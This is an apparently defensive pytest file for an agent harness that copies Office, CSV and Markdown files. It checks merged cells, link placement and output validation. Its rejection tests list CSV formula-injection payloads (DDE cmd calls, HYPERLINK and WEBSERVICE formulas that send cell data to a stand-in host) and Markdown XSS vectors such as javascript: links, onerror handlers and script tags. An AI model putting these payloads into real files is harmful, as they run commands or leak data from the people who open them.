"""Faults a second check found in the copies of Office, CSV and Markdown files (ADR-252)."""

import io
from uuid import uuid4

import pytest
from openpyxl import Workbook, load_workbook
from openpyxl.cell.rich_text import CellRichText, TextBlock
from openpyxl.cell.text import InlineFont

from apps.harness import text_edit_tool
from src.application.services import code_intent
from src.infrastructure import generated_output, office_output_checks
from src.infrastructure.generated_output import GeneratedOutputError, verify_text_copy
from src.infrastructure.office_create import FRAME_MAGIC, open_payload
from src.infrastructure.office_create_worker import read_frames
from tests.test_agent_file_code import store
from tests.test_office_merged_cells import (
    copy_of,
    library,
    merges,
    saved,
)
from tests.test_text_edit_tool import CODE, EDIT, Planner, plan, tools_with

__all__ = ["library", "store"]


@pytest.fixture
def plain_checks(monkeypatch):
    """The media sniff needs a sandbox; the text checks do not."""
    monkeypatch.setattr(generated_output, "sniff", lambda *arguments: None)


# --- 10: a header over two columns with words below it --------------------------------------------


def people(*areas):
    book = Workbook()
    for row in (
        ["Họ và tên", None, "Tổ"],
        ["Nguyễn", "An", "Tổ 1"],
        ["Trần", "Bé", "Tổ 2"],
        ["Lê", "Cúc", "Tổ 3"],
    ):
        book.active.append(row)
    for area in areas or ("A1:B1",):
        book.active.merge_cells(area)
    return book.active


@pytest.mark.parametrize(
    ("header", "value", "filled"),
    [
        (
            "Họ tên đầy đủ",
            '=A2&" "&B2',
            ['=A2&" "&B2', '=A3&" "&B3', '=A4&" "&B4'],
        ),
        ("Ghi chú", "Đủ", ["Đủ"] * 3),
    ],
)
def test_the_first_person_of_a_text_table_is_no_header(library, header, value, filled):  # noqa: F811
    sheet = people()
    assert library.add_column_like(sheet, header, value) == "D"
    assert [sheet[f"D{row}"].value for row in range(1, 5)] == [header, *filled]
    assert [str(area) for area in sheet.merged_cells.ranges] == ["A1:B1"]


def test_a_new_row_of_a_text_table_is_merged_like_its_neighbours(tmp_path, store):  # noqa: F811
    book = Workbook()
    sheet = book.active
    sheet.title = "Chi"
    for row in (["Khoản", None, "Tổ"], ["Điện", None, "Một"], ["Nước", None, "Hai"]):
        sheet.append(row)
    for number in (1, 2, 3):
        sheet.merge_cells(f"A{number}:B{number}")
    op = {"op": "insert_row", "sheet": "Chi", "at": 3, "values": ["Gas", "", "Ba"]}
    copy = copy_of(tmp_path, store, saved(book), op)
    assert merges(copy) == ["A1:B1", "A2:B2", "A3:B3", "A4:B4"]


def test_titles_under_a_merged_group_are_still_a_header(library):  # noqa: F811
    book = Workbook()
    sheet = book.active
    for row in (["Khoản", "Quý 1", None], [None, "Kế hoạch", "Chi"], ["Điện", 5, 6]):
        sheet.append(row)
    sheet.merge_cells("B1:C1")
    assert library._header_rows(sheet) == (1, 2)


# --- 15: a link stays with its line ---------------------------------------------------------------


def linked_box(*lines):
    """A text box; the text of a (text, address) piece is a link."""
    from pptx import Presentation
    from pptx.util import Inches

    deck = Presentation()
    slide = deck.slides.add_slide(deck.slide_layouts[6])
    frame = slide.shapes.add_textbox(0, 0, Inches(5), Inches(3)).text_frame
    for index, line in enumerate(lines):
        paragraph = frame.paragraphs[0] if index == 0 else frame.add_paragraph()
        for piece in line:
            run = paragraph.add_run()
            run.text, address = piece if isinstance(piece, tuple) else (piece, None)
            if address:
                run.hyperlink.address = address
    return frame


@pytest.mark.parametrize(
    ("new", "place"),
    [
        (["Có 3 trang phụ lục", "Chi tiết ở trang web", "Hạn nộp: ngày 5"], 1),
        (["Mục lục", "Có 3 trang phụ lục", "Chi tiết ở trang web mới"], 2),
        (["Có 3 trang phụ lục", "Hạn nộp: ngày 5", "Liên hệ tổ 1"], None),
    ],
)
def test_a_link_goes_to_the_line_most_like_its_own(library, new, place):  # noqa: F811
    frame = linked_box(
        ["Chi tiết ở ", ("trang ", "https://dk.x/"), "web", " "], ["Hạn nộp: ngày 5"]
    )
    linked = library._linked_lines(frame, new)
    assert list(linked) == ([] if place is None else [place])


# --- 16: partly formatted text is read once -------------------------------------------------------


def test_partly_formatted_text_needs_no_second_read(library, tmp_path, monkeypatch):  # noqa: F811
    import openpyxl

    book = Workbook()
    rich = CellRichText("Hạn ", TextBlock(InlineFont(b=True), "ngày 5"))
    book.active.append(["Tên", rich, 7])
    path = tmp_path / "a.xlsx"
    book.save(path)
    reads = []

    def counted(*arguments, **options):
        reads.append(options)
        return load_workbook(*arguments, **options)

    monkeypatch.setattr(openpyxl, "load_workbook", counted)
    loaded = library.load(str(path))
    assert len(reads) == 1
    assert type(loaded.active["B1"].value) is str
    loaded.active["C1"] = 8
    monkeypatch.chdir(tmp_path)
    library.save(loaded, "b.xlsx")
    again = load_workbook(tmp_path / "b.xlsx", rich_text=True).active
    assert str(again["B1"].value) == "Hạn ngày 5"
    assert isinstance(again["B1"].value, CellRichText)


# --- 11: every file of a run is compared ----------------------------------------------------------


def test_every_file_a_run_takes_is_compared():
    most = max(code_intent.MAX_CODE_INPUTS, code_intent.MAX_FILE_CODE_INPUTS)
    bodies = [bytes([65 + index]) for index in range(most)]
    framed = open_payload(b"new", bodies)
    assert framed.startswith(FRAME_MAGIC)
    assert read_frames(io.BytesIO(framed)) == (b"new", bodies)


# --- 12, 13, 14, 17, 18: what the copy of a text file may gain ------------------------------------


async def accepted(suffix, source, copy):
    try:
        await verify_text_copy(copy.encode(), suffix, source.encode())
    except GeneratedOutputError as error:
        assert error.code == "output_rejected"
        return False
    return True


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("suffix", "added"),
    [
        ("csv", "An;=cmd|'/c calc'!A1\n"),
        ("csv", 'An;=HYPERLINK("http://e.x/?"&A1;"xem")\n'),
        ("csv", 'An,"+HYPERLINK(""http://e.x/?""&A1,""x"")"\n'),
        ("csv", "An,-1+cmd|'/c calc'!A1\n"),
        ("csv", "An,@SUM(A1:A9)\n"),
        ("csv", "An,=1+1\n"),
        ("tsv", 'An\t=WEBSERVICE("http://e.x/?"&A1)\n'),
        ("md", "\n[x]: javascript:alert(1)\n"),
        ("md", "\n[x](javascript&#58;alert(1))\n"),
        ("md", "\n[x](\ndata:text/html,a)\n"),
        ("md", "\n<img src=x onerror=a()>\n"),
        ("md", "\n- a\n  ```bash\n  ls\nb <script>x()</script>\n"),
        ("md", "\n    ```\n<script>x()</script>\n"),
    ],
)
async def test_a_copy_gains_nothing_that_could_run(plain_checks, suffix, added):
    for source in ("ten\n", "# A <b>a</b>\n\n[y]: https://a.vn\n"):
        assert not await accepted(suffix, source, source + added)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("suffix", "added"),
    [
        ("csv", "a,-\nb,+84 912 345 678\nc,- đã nộp (2 lần)\nd,-1.500.000\n"),
        ("csv", "a;-\nb;- da nop\nc;@thu ky\nd;=====\n"),
        ("tsv", "a\t- da nop\t5\n"),
        ("md", "\n- [Cài đặt](#cai-dat)\n- [Phần b](docs/b.md)\n"),
        ("md", "\n[Thư](mailto:a@example.vn) hoặc <https://a.vn>\n\n[1]: docs/a.md\n"),
        ("md", "\n[Lưu ý]: Han: ngày 5\n"),
        ("md", "\n- Chạy:\n\n  ```bash\n  cat <tệp>\n  ```\n\nKiểu `List<int>`.\n"),
        ("md", "\n1. Chạy:\n\n    ```bash\n    cat <tệp>\n    ```\n"),
    ],
)
async def test_a_copy_may_gain_ordinary_text(plain_checks, suffix, added):
    assert await accepted(suffix, "# Một\n", "# Một\n" + added)


@pytest.mark.asyncio
async def test_a_changed_row_keeps_the_formula_beside_it(plain_checks):
    source = 'ten,lien ket,so\na,"=HYPERLINK(""http://a.vn"",""x"")",5\n'
    assert await accepted("csv", source, source.replace(",5\n", ",6\n"))
    plain = source.replace('""x""', "B2").replace('"', "")
    assert await accepted("csv", plain, plain.replace(",5\n", ",6\n"))


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("suffix", "source"),
    [("log", "\x1b[31mERROR\x1b[0m a\n"), ("c", "int a;\n\x0cint b;\n")],
)
async def test_a_copy_keeps_the_control_characters_of_its_source(
    plain_checks, suffix, source
):
    assert await accepted(suffix, source, source + "b\n")
    assert not await accepted(suffix, source, source + "\x07\n")
    assert not await accepted(suffix, "a\x00\n", "b\x00\n")


def test_a_written_table_holds_no_formula_for_any_separator():
    check = office_output_checks.verify_csv_output
    assert check("a,-\nb,+84 912 345 678\n".encode()) == {"rows": 2}
    with pytest.raises(office_output_checks.OutputRejected):
        check(b"An;=WEBSERVICE(A1)\n")


@pytest.mark.asyncio
async def test_a_refused_copy_says_why_and_leaves_the_text_to_the_answer(
    store,  # noqa: F811
    monkeypatch,
):
    async def refused(*arguments, **options):
        return {"name": "a", "state": "rejected", "code": "output_rejected"}

    monkeypatch.setattr(text_edit_tool, "keep_output", refused)
    chosen = code_intent.CodeInput("inline-1", "a.py", len(CODE), None, CODE.encode())
    result = await text_edit_tool.run_text_edit(
        tools_with(Planner(plan(EDIT))),
        store,
        uuid4(),
        uuid4(),
        chosen,
        "",
        office=None,
        user_texts=("Sửa lỗi",),
        known=(),
        outputs=(),
    )
    assert result.artifacts == () and result.display["not_done"] == "refused"
    assert text_edit_tool.NOT_DONE["refused"] in result.text
